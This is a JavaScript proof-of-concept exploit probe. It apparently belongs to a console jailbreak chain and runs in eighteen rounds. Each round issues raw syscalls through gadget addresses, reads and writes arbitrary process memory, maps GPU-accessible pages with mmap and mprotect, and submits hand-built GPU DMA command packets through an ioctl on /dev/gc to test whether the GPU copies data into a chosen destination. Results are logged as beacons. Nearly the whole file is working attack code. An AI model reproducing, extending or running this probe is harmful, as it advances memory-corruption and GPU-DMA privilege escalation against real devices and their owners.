// p923 -- p922 with the destination's second shape: mmap 0x33, or -- refused -- mmap 0x11 raised by mprotect
// (bench hex0x42424242, 2026-12-19). Derived from p922_packet_fixed.js by script; p922 is untouched.
//
// WHY: p922 asks for the destination with mmap(anon, 0x33) in one call, and that call has never been
// measured on 14.10 (section 8.1). If it is refused, p922 stops at dest_mmap_refused. This probe
// does not stop: it maps the destination with 0x11 -- the protection 2m measured accepted by mmap --
// and raises it with mprotect, the call 2m measured returning 0 on a GPU page (gate 4b, 0x13).
//
// THE RULE (section 8.3): the two paths have the SAME number of rounds up to their first common
// round (12), and every round depends only on the round immediately before it. On the direct path
// rounds 10 and 11 return one integer and do nothing else. MPROTECT is a named constant.
//
//   r0..r8   as p922: scratch; "/dev/gc"; open; shm_open; ftruncate; mmap P (0x11); mmap W; sentinel
//            through W; mmap DEST (0x33)
//   r9       verdict of that mmap. Accepted -> Ddirect. Refused -> mmap DEST with 0x11 (announced)
//   r10      direct: no-op. fallback: verdict, then mprotect(D, 0x13)
//   r11      direct: no-op. fallback: verdict, then mprotect(D, 0x33)
//   r12      both: (fallback: verdict of the last mprotect), read P, map the command page C (0x13)
//   r13..r16 as p922's r10..r13: verdict of C; paint; readback + before image; submit + sleep; scan
//
// READING (what p922 cannot tell apart):
//   GV3_R7 via=mmap_0x33 with an address           the direct form is accepted on 14.10
//   GV3_R7 errno=N, GV3_CALL mmap_dest_fallback    the direct form is refused; N is the measurement
//   GV3_R7c / GV3_R7d = 0                          GPU_R and GPU_W can be RAISED on an anon page
//   GV3_R7c / GV3_R7d = -1                         they cannot: the errno says which
//   then the verdicts of p922 (GPU_SEES_GPU_PAGE, SUBMIT_NO_COPY_NO_WRITEBACK, ...)
// errno is read only after a -1. Re-assignable globals.
function gv3_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 18;

  if (!globalThis.GV3) {
    globalThis.GV3 = {
      MMAP: 477, OPEN: 5, FTRUNCATE: 480, SHM_OPEN: 482, IOCTL: 54, NANOSLEEP: 240, MPROTECT: 74,
      PROT_R: 1, PROT_W: 2, PROT_GPU_R: 0x10, PROT_GPU_W: 0x20, MAP_SHARED: 1, MAP_PRIVATE: 2, MAP_ANON: 0x1000, O_RDWR: 2,
      GC_SUBMIT: 0xc0108102,
      page: 0, P: 'na', W: 'na', D: 'na', C: 'na', e_C: 'na', done: false,
      gcfd: 'na', e_gc: 'na', shmfd: 'na', e_shm: 'na', ftr: 'na', e_ftr: 'na',
      e_P: 'na', e_W: 'na', e_D: 'na', wGot: null, pGot: null, io: 'na', e_io: 'na', dGot: null,
      argChanged: 'na', dSent: 'na', dOdd: 'na', dFirstOdd: 'na',
    };
    const K = globalThis.GV3;
    K.PATH = '/dev/gc';
    K.SENT = 0x5a5a5a5a5a5a5a5an;
    K.DFILL = 0xbdbdbdbdbdbdbdbdn;
    K.HDR = 0xc0055002n;
      K.HDR  = 0xc0055002n;        // pm4 type3, opcode 0x50, count 5: hdr, ctrl, src(2), dst(2), len = 6 dwords
      K.CTRL = 0x8c00c000n;        // the dma control dword (MotoSquid probe722 L153-163). p919/p920 sent 0xdec05005 and 0: count 7872 for 8 dwords
  }
  const K = globalThis.GV3;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 'na' : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));
  const getpid = () => [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
  const call = (address, args) => ({ address: address, args: args });
  const sc = (id, args) => ({ rax: id, address: T.syscall_wrapper, args: args });
  const store = (val, addr) => ({ rax: val, address: T.store_rax, args: [addr] });
  const errnoAt = (ptr) => {
    if (typeof ptr !== 'bigint' || ptr === 0n) return 'no_pointer';
    try {
      const b = read_memory(Number(ptr), 4, 'ERRNO_GV3');
      return String((b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0);
    } catch (e) { return 'read_failed'; }
  };
  const readQ = (addr, label) => {
    const b = read_memory(Number(addr), 8, label);
    let q = 0n;
    for (let i = 7; i >= 0; i--) q = (q << 8n) | BigInt(b[i]);
    return q;
  };
  const code = (ret, e) => (ret === -1) ? e : (ret === 'na' ? 'na' : '0');
  const hx = v => (v === 'na' || v === undefined || v === null) ? 'na' : '0x' + (v >>> 0).toString(16);
  const paintPath = () => {
    const bytes = [];
    for (let i = 0; i < K.PATH.length; i++) bytes.push(K.PATH.charCodeAt(i));
    bytes.push(0);
    while (bytes.length % 8) bytes.push(0);
    const out = [];
    for (let i = 0; i < bytes.length; i += 8) {
      let q = 0n;
      for (let j = 7; j >= 0; j--) q = (q << 8n) | BigInt(bytes[i + j]);
      out.push(store(q, K.page + i));
    }
    return out;
  };
  const finish = (verdict, extra) => {
    beacon('GV3_SUM', 'gcfd=' + K.gcfd + '|shmfd=' + K.shmfd + '|ftruncate=' + K.ftr +
      '|P=' + hx(K.P) + '|W=' + hx(K.W) + '|D=' + hx(K.D) +
      '|W_readback=' + (K.wGot === null ? 'none' : '0x' + K.wGot.toString(16)) +
      '|P_read=' + (K.pGot === null ? 'none' : '0x' + K.pGot.toString(16)) +
      '|ioctl=' + K.io + '|errno_ioctl=' + code(K.io, K.e_io) +
      '|D_at_1000=' + (K.dGot === null ? 'not_reached' : '0x' + K.dGot.toString(16)) +
      '|arg_changed=' + K.argChanged + '|D_sent_qwords=' + K.dSent + '|D_changed_qwords=' + K.dChanged + '|D_odd_qwords=' + K.dOdd +
      '|D_first_changed=0x' + K.dFirstOdd +
      '|verdict=' + verdict + '|done=1' + (extra ? '|' + extra : ''));
    flush_beacons();
    K.done = true;
  };

  let plan;
  if (r === 0) {
    plan = [sc(K.MMAP, [0, 0x4000, 3, K.MAP_ANON, 0xffffffff, 0])];
  } else if (r === 1) {
    K.page = s64(P[1]);
    beacon('GV3_SETUP', 'page=' + hx(K.page) + '|done=1');
    flush_beacons();
    if (!(Number.isSafeInteger(K.page) && K.page > 0x10000)) { finish('scratch_mmap_refused'); plan = getpid(); }
    else {
      plan = paintPath().concat([getpid()[0]]);
      beacon('GV3_CALL', 'op=paint_path|len=' + K.PATH.length);
      flush_beacons();
    }
  } else if (r === 2) {
    if (K.done) { plan = getpid(); }
    else {
      const q = readQ(K.page, 'GV3_PATH');
      K.pathOk = (q === 0x0063672f7665642fn);
      beacon('GV3_WRITE', 'readback=' + (K.pathOk ? 'ok' : 'mismatch') + '|done=1');
      flush_beacons();
      if (!K.pathOk) { finish('PATH_PAINT_FAILED'); plan = getpid(); }
      else {
        beacon('GV3_CALL', 'op=open|path=page|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.OPEN, [K.page, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 3) {
    if (K.done) { plan = getpid(); }
    else {
      K.gcfd = s64(P[1]); K.e_gc = errnoAt(P[2]);
      beacon('GV3_R1', 'open_gc=' + K.gcfd + '|errno=' + code(K.gcfd, K.e_gc) + '|done=1');
      flush_beacons();
      if (!(K.gcfd > 2 && K.gcfd < 64)) { finish('GC_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('GV3_CALL', 'op=shm_open|path=SHM_ANON|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.SHM_OPEN, [1, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 4) {
    if (K.done) { plan = getpid(); }
    else {
      K.shmfd = s64(P[1]); K.e_shm = errnoAt(P[2]);
      beacon('GV3_R2', 'shm_open=' + K.shmfd + '|errno=' + code(K.shmfd, K.e_shm) + '|done=1');
      flush_beacons();
      if (!(K.shmfd > 2 && K.shmfd < 64)) { finish('SHM_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('GV3_CALL', 'op=ftruncate|fd=' + K.shmfd + '|len=0x4000');
        flush_beacons();
        plan = [sc(K.FTRUNCATE, [K.shmfd, 0x4000]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 5) {
    if (K.done) { plan = getpid(); }
    else {
      K.ftr = s64(P[1]); K.e_ftr = errnoAt(P[2]);
      beacon('GV3_R3', 'ftruncate=' + K.ftr + '|errno=' + code(K.ftr, K.e_ftr) + '|done=1');
      flush_beacons();
      if (K.ftr === -1) { finish('FTRUNCATE_REFUSED'); plan = getpid(); }
      else {
        beacon('GV3_CALL', 'op=mmap_priv|fd=' + K.shmfd + '|prot=0x11|MAP_PRIVATE|len=0x4000|warn=prot_0x10_on_shm');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_GPU_R, K.MAP_PRIVATE, K.shmfd, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 6) {
    if (K.done) { plan = getpid(); }
    else {
      K.P = s64(P[1]); K.e_P = errnoAt(P[2]);
      beacon('GV3_R4', 'P=' + hx(K.P) + '|errno=' + code(K.P, K.e_P) + '|done=1');
      flush_beacons();
      if (K.P === -1) { finish('SHM_GPU_BIT_REFUSED'); plan = getpid(); }
      else {
        beacon('GV3_CALL', 'op=mmap_shared_rw|fd=' + K.shmfd + '|prot=3|MAP_SHARED|len=0x4000');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_W, K.MAP_SHARED, K.shmfd, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 7) {
    if (K.done) { plan = getpid(); }
    else {
      K.W = s64(P[1]); K.e_W = errnoAt(P[2]);
      beacon('GV3_R5', 'W=' + hx(K.W) + '|errno=' + code(K.W, K.e_W) + '|done=1');
      flush_beacons();
      if (K.W === -1) { finish('plain_mmap_refused'); plan = getpid(); }
      else {
        beacon('GV3_CALL', 'op=store_sentinel|addr=' + hx(K.W + 0x1000) + '|val=0x' + K.SENT.toString(16) + '|via=plain_MAP_SHARED');
        flush_beacons();
        plan = [store(K.SENT, K.W + 0x1000), getpid()[0]];
      }
    }
  } else if (r === 8) {
    if (K.done) { plan = getpid(); }
    else {
      K.wGot = readQ(K.W + 0x1000, 'GV3_W');
      const landed = (K.wGot === K.SENT);
      beacon('GV3_R6', 'W_readback=0x' + K.wGot.toString(16) + '|landed=' + (landed ? 1 : 0) + '|done=1');
      flush_beacons();
      if (!landed) { finish('VOID_plain_write_did_not_land'); plan = getpid(); }
      else {
        // the destination must be in the GPU's page table too: probe722 maps DST 0x33 (R|W|GPU_R|GPU_W).
        // p919/p920 used prot 3 with no GPU bit -- the GPU had nowhere to write. Never measured on 14.10.
        beacon('GV3_CALL', 'op=mmap_dest|prot=0x33|MAP_ANON|len=0x4000|warn=PROT_GPU_W_on_anon_never_measured');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_W | K.PROT_GPU_R | K.PROT_GPU_W, K.MAP_ANON, 0xffffffff, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 9) {
    if (K.done) { plan = getpid(); }
    else {
      K.D = s64(P[1]); K.e_D = errnoAt(P[2]);
      beacon('GV3_R7', 'D=' + hx(K.D) + '|errno=' + code(K.D, K.e_D) + '|via=mmap_0x33|done=1');
      flush_beacons();
      if (K.D !== -1) {
        // the direct form was accepted. The destination is GPU-writable already. The next round
        // (10) will find nothing to raise and will go on to read P and map the command page.
        K.Ddirect = true;
        plan = getpid();
      } else {
        // 0x33 refused at mmap. Do NOT stop: the fallback is the protection RAISED on a 0x11 page,
        // the call 2m measured returning 0 on the shm page (gate 4b). Announced, then asked.
        K.Ddirect = false;
        beacon('GV3_CALL', 'op=mmap_dest_fallback|prot=0x11|MAP_ANON|len=0x4000|why=mmap_0x33_refused_errno=' + K.e_D);
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_GPU_R, K.MAP_ANON, 0xffffffff, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 10) {
    if (K.done) { plan = getpid(); }
    else if (K.Ddirect) {
      // direct path: nothing to raise. Keep the round so the two paths have the SAME number of
      // rounds up to their first common one (the rule of section 8.3). The shape returned here is
      // the same the fallback's round returns for its verdict: one integer.
      plan = getpid();
    } else {
      K.D = s64(P[1]); K.e_D = errnoAt(P[2]);
      beacon('GV3_R7b', 'D=' + hx(K.D) + '|errno=' + code(K.D, K.e_D) + '|via=mmap_0x11_fallback|done=1');
      flush_beacons();
      if (K.D === -1) { finish('dest_mmap_refused'); plan = getpid(); }
      else {
        beacon('GV3_CALL', 'op=mprotect_dest|addr=' + hx(K.D) + '|prot=0x13|warn=GPU_R_by_mprotect_on_anon');
        flush_beacons();
        plan = [sc(K.MPROTECT, [K.D, 0x4000, K.PROT_R | K.PROT_W | K.PROT_GPU_R]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 11) {
    if (K.done || K.Ddirect) { plan = getpid(); }
    else {
      K.Dprot1 = s64(P[1]);
      beacon('GV3_R7c', 'mprotect_0x13=' + K.Dprot1 + '|errno=' + code(K.Dprot1, errnoAt(P[2])) + '|done=1');
      flush_beacons();
      if (K.Dprot1 === -1) { finish('dest_mprotect_0x13_refused'); plan = getpid(); }
      else {
        beacon('GV3_CALL', 'op=mprotect_dest_w|addr=' + hx(K.D) + '|prot=0x33|warn=GPU_W_by_mprotect_never_measured');
        flush_beacons();
        plan = [sc(K.MPROTECT, [K.D, 0x4000, K.PROT_R | K.PROT_W | K.PROT_GPU_R | K.PROT_GPU_W]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 12) {
    if (K.done) { plan = getpid(); }
    else {
      if (!K.Ddirect) {
        // fallback path: the previous round was mprotect(D, 0x33). Read its verdict.
        K.Dprot2 = s64(P[1]);
        beacon('GV3_R7d', 'mprotect_0x33=' + K.Dprot2 + '|errno=' + code(K.Dprot2, errnoAt(P[2])) + '|done=1');
        flush_beacons();
        if (K.Dprot2 === -1) { finish('dest_mprotect_0x33_refused'); plan = getpid(); return plan; }
      }
      // both paths meet here: read P, confirm the object's bytes are in it, map the command page.
      beacon('GV3_CALL', 'op=read_P|addr=' + hx(K.P + 0x1000) + '|len=8');
      flush_beacons();
      K.pGot = readQ(K.P + 0x1000, 'GV3_P');
      const pop = (K.pGot === K.SENT);
      beacon('GV3_R8', 'P_read=0x' + K.pGot.toString(16) + '|populated=' + (pop ? 1 : 0) + '|done=1');
      flush_beacons();
      if (!pop) { finish('GPU_PAGE_NOT_POPULATED'); plan = getpid(); }
      else {
        beacon('GV3_CALL', 'op=mmap_cmd|prot=0x13|MAP_ANON|len=0x4000|warn=PROT_GPU_R_on_anon_never_measured');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_W | K.PROT_GPU_R, K.MAP_ANON, 0xffffffff, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 13) {
    if (K.done) { plan = getpid(); }
    else {
      K.C = s64(P[1]); K.e_C = errnoAt(P[2]);
      beacon('GV3_R8b', 'C=' + hx(K.C) + '|errno=' + code(K.C, K.e_C) + '|done=1');
      flush_beacons();
      if (K.C === -1) { finish('cmd_mmap_refused'); plan = getpid(); }
      else {
          // the timespec for the nanosleep goes on the scratch page at +0x100: {0, 200000000}
          // ONLY the packet lives on the command page (the GPU reads it). The ibd and the arg are read by the
          // KERNEL with copyin: probe722 keeps them in plain malloc'd memory (p722M, L125/L347/L348), so here
          // they stay on the CPU scratch page, as p919/p920 had them. ts is read by the CPU too.
          const pkt = K.C, ibd = K.page + 0xc0, arg = K.page + 0x40, ts = K.page + 0x100;
          const lo32 = v => BigInt.asUintN(32, v), hi32 = v => BigInt.asUintN(32, v >> 32n);
          const src = BigInt(K.P), dst = BigInt(K.D);
          const dw = [K.HDR, K.CTRL, lo32(src), hi32(src), lo32(dst), hi32(dst), 0x4000n, 0n];   // length 0x4000: gist L116 and probe722 L162 both pass it (p919/p920 sent 0x1000)
          K.dw = dw;
          const q = (i) => (dw[i + 1] << 32n) | dw[i];
          K.pktAddr = pkt; K.ibdAddr = ibd; K.argAddr = arg; K.tsAddr = ts;
          plan = [
            store(K.DFILL, K.D + 0x1000),
            store(q(0), pkt), store(q(2), pkt + 8), store(q(4), pkt + 0x10), store(q(6), pkt + 0x18),
            store(0xc0023f00n, ibd), store(BigInt(pkt), ibd + 8), store(7n, ibd + 0x10),
            store(0x0000000100000000n, arg), store(BigInt(ibd), arg + 8),
            store(0n, ts), store(200000000n, ts + 8),
            getpid()[0],
          ];
          beacon('GV3_CALL', 'op=paint_packet|pkt=' + hx(pkt) + '|ibd=' + hx(ibd) + '|arg=' + hx(arg) + '|ts=' + hx(ts) + '|src=' + hx(K.P) + '|dst=' + hx(K.D) + '|hdr=0x' + K.HDR.toString(16));
          flush_beacons();
      }
    }
  } else if (r === 14) {
    if (K.done) { plan = getpid(); }
    else {
      const pkt = K.pktAddr, ibd = K.ibdAddr, arg = K.argAddr, ts = K.tsAddr;
      let ok = true, bad = '';
      for (let i = 0; i < 8; i += 2) {
        const got = readQ(pkt + i * 4, 'GV3_PKT');
        const want = (K.dw[i + 1] << 32n) | K.dw[i];
        if (got !== want) { ok = false; bad += 'pkt' + i + '=0x' + got.toString(16) + ' '; }
      }
      const a0 = readQ(arg, 'GV3_ARG'), a1 = readQ(arg + 8, 'GV3_ARG');
      const i0 = readQ(ibd, 'GV3_IBD'), i1 = readQ(ibd + 8, 'GV3_IBD'), i2 = readQ(ibd + 0x10, 'GV3_IBD');
      const t0 = readQ(ts, 'GV3_TS'), t1 = readQ(ts + 8, 'GV3_TS');
      if (a0 !== 0x0000000100000000n || a1 !== BigInt(ibd)) { ok = false; bad += 'arg '; }
      if (i0 !== 0xc0023f00n || i1 !== BigInt(pkt) || i2 !== 7n) { ok = false; bad += 'ibd '; }
      if (t0 !== 0n || t1 !== 200000000n) { ok = false; bad += 'ts '; }
      K.argPainted = [a0, a1]; K.ibdPainted = [i0, i1, i2]; K.pktPainted = K.dw.slice();
      beacon('GV3_WRITE', 'which=packet|readback=' + (ok ? 'ok' : 'mismatch') + (bad ? '|bad=' + bad.trim() : '') + '|done=1');
      flush_beacons();
      // the BEFORE image of D, whole, taken after the pre-fill landed and before the submit
      K.dBefore = []; let snapErr = '';
      for (let off = 0; off < 0x4000; off += 64) {
        try { K.dBefore.push(read_memory(Number(K.D) + off, 64, 'GV3_DBEFORE')); }
        catch (e) { snapErr = 'snapshot_failed@0x' + off.toString(16); break; }
      }
      beacon('GV3_WRITE', 'which=D_before|chunks=' + K.dBefore.length + '|at_1000=0x' + readQ(K.D + 0x1000, 'GV3_DPRE').toString(16) + (snapErr ? '|' + snapErr : '') + '|done=1');
      flush_beacons();
      if (!ok || snapErr) { finish(snapErr ? 'D_SNAPSHOT_FAILED' : 'PACKET_PAINT_FAILED'); plan = getpid(); }
      else {
        // submit, then sleep 200 ms in the same round: a late completion (b) lands before the read
        beacon('GV3_CALL', 'op=ioctl_submit|fd=' + K.gcfd + '|cmd=0xc0108102|arg=' + hx(arg) + '|then=nanosleep_200ms|warn=answered_in_2r');
        flush_beacons();
        plan = [sc(K.IOCTL, [K.gcfd, K.GC_SUBMIT, arg]), call(T.errno_fn, []), sc(K.NANOSLEEP, [ts, 0]), getpid()[0]];
      }
    }
  } else if (r === 15) {
    if (K.done) { plan = getpid(); }
    else {
      K.io = s64(P[1]); K.e_io = errnoAt(P[2]);
      const slept = s64(P[3]);
      K.dGot = readQ(K.D + 0x1000, 'GV3_D');
      beacon('GV3_R9', 'ioctl=' + K.io + '|errno=' + code(K.io, K.e_io) + '|nanosleep=' + slept + '|D_at_1000=0x' + K.dGot.toString(16) + '|done=1');
      flush_beacons();
      plan = getpid();
    }
  } else if (r === 16) {
    if (K.done) { plan = getpid(); }
    else {
      const pkt = K.pktAddr, ibd = K.ibdAddr, arg = K.argAddr;
      // 1. what did the driver write back?
      const a0 = readQ(arg, 'GV3_ARG2'), a1 = readQ(arg + 8, 'GV3_ARG2');
      const i0 = readQ(ibd, 'GV3_IBD2'), i1 = readQ(ibd + 8, 'GV3_IBD2'), i2 = readQ(ibd + 0x10, 'GV3_IBD2');
      let pktSame = true;
      for (let i = 0; i < 8; i += 2) {
        if (readQ(pkt + i * 4, 'GV3_PKT2') !== ((K.pktPainted[i + 1] << 32n) | K.pktPainted[i])) pktSame = false;
      }
      const argSame = (a0 === K.argPainted[0] && a1 === K.argPainted[1]);
      const ibdSame = (i0 === K.ibdPainted[0] && i1 === K.ibdPainted[1] && i2 === K.ibdPainted[2]);
      K.argChanged = (argSame && ibdSame && pktSame) ? 0 : 1;
      const after = 'after_arg=0x' + a0.toString(16) + ',0x' + a1.toString(16) + '|after_ibd=0x' + i0.toString(16) + ',0x' + i1.toString(16) + ',' + i2.toString(16) + '|pkt_same=' + (pktSame ? 1 : 0);
      beacon('GV3_R10', 'arg_same=' + (argSame ? 1 : 0) + '|ibd_same=' + (ibdSame ? 1 : 0) + '|pkt_same=' + (pktSame ? 1 : 0) + '|' + after + '|done=1');
      flush_beacons();
      // 2. all of D, against a snapshot taken BEFORE the submit (K.dBefore, round 10). Only one
      //    qword of D was ever pre-filled; the rest is whatever the pager gave. "Touched" is
      //    therefore "differs from its own before-image", whatever the value.
      const toQ = (bytes, k) => { let q = 0n; for (let j = 7; j >= 0; j--) q = (q << 8n) | BigInt(bytes[k + j]); return q; };
      let sent = 0, changed = 0, odd = 0, firstCh = -1, readErr = '';
      for (let off = 0; off < 0x4000; off += 64) {
        let b;
        try { b = read_memory(Number(K.D) + off, 64, 'GV3_DSCAN'); } catch (e) { readErr = 'scan_failed@0x' + off.toString(16); break; }
        const was = K.dBefore[off / 64];                    // same 64-byte chunk of the before image
        for (let k = 0; k < 64; k += 8) {
          const q = toQ(b, k);
          if (q === K.SENT) sent++;
          if (q !== toQ(was, k)) { changed++; if (firstCh < 0) firstCh = off + k; }
          if (q !== K.DFILL && q !== 0n && q !== K.SENT) odd++;
        }
      }
      K.dSent = sent; K.dChanged = changed; K.dOdd = odd; K.dFirstOdd = firstCh < 0 ? 'none' : firstCh.toString(16);
      K.dScanErr = readErr;
      beacon('GV3_R11', 'D_sent_qwords=' + sent + '|D_changed_qwords=' + changed + '|D_odd_qwords=' + odd + '|D_first_changed=' + K.dFirstOdd + (readErr ? '|' + readErr : '') + '|done=1');
      flush_beacons();
      let verdict;
      if (K.io === -1) verdict = 'GV3_SUBMIT_REFUSED';
      else if (K.dGot === K.SENT) verdict = 'GPU_SEES_GPU_PAGE';
      else if (K.argChanged) verdict = 'SUBMIT_ARG_WRITTEN_BACK';
      else if (sent > 0 || changed > 0) verdict = 'COPY_LANDED_ELSEWHERE';
      else verdict = 'SUBMIT_NO_COPY_NO_WRITEBACK';
      finish(verdict, 'D_scan_bytes=0x4000' + (readErr ? '|' + readErr : ''));
      plan = getpid();
    }
  } else {
    plan = getpid();
  }

  globalThis.POC_TAGS = ['call0', 'call1', 'call2'];
  return plan;
}

function gv3_done() {
  return (globalThis.POC_ROUND || 0) >= 16 || (globalThis.GV3 && globalThis.GV3.done === true);
}

var poc_run = gv3_run;
var poc_done = gv3_done;
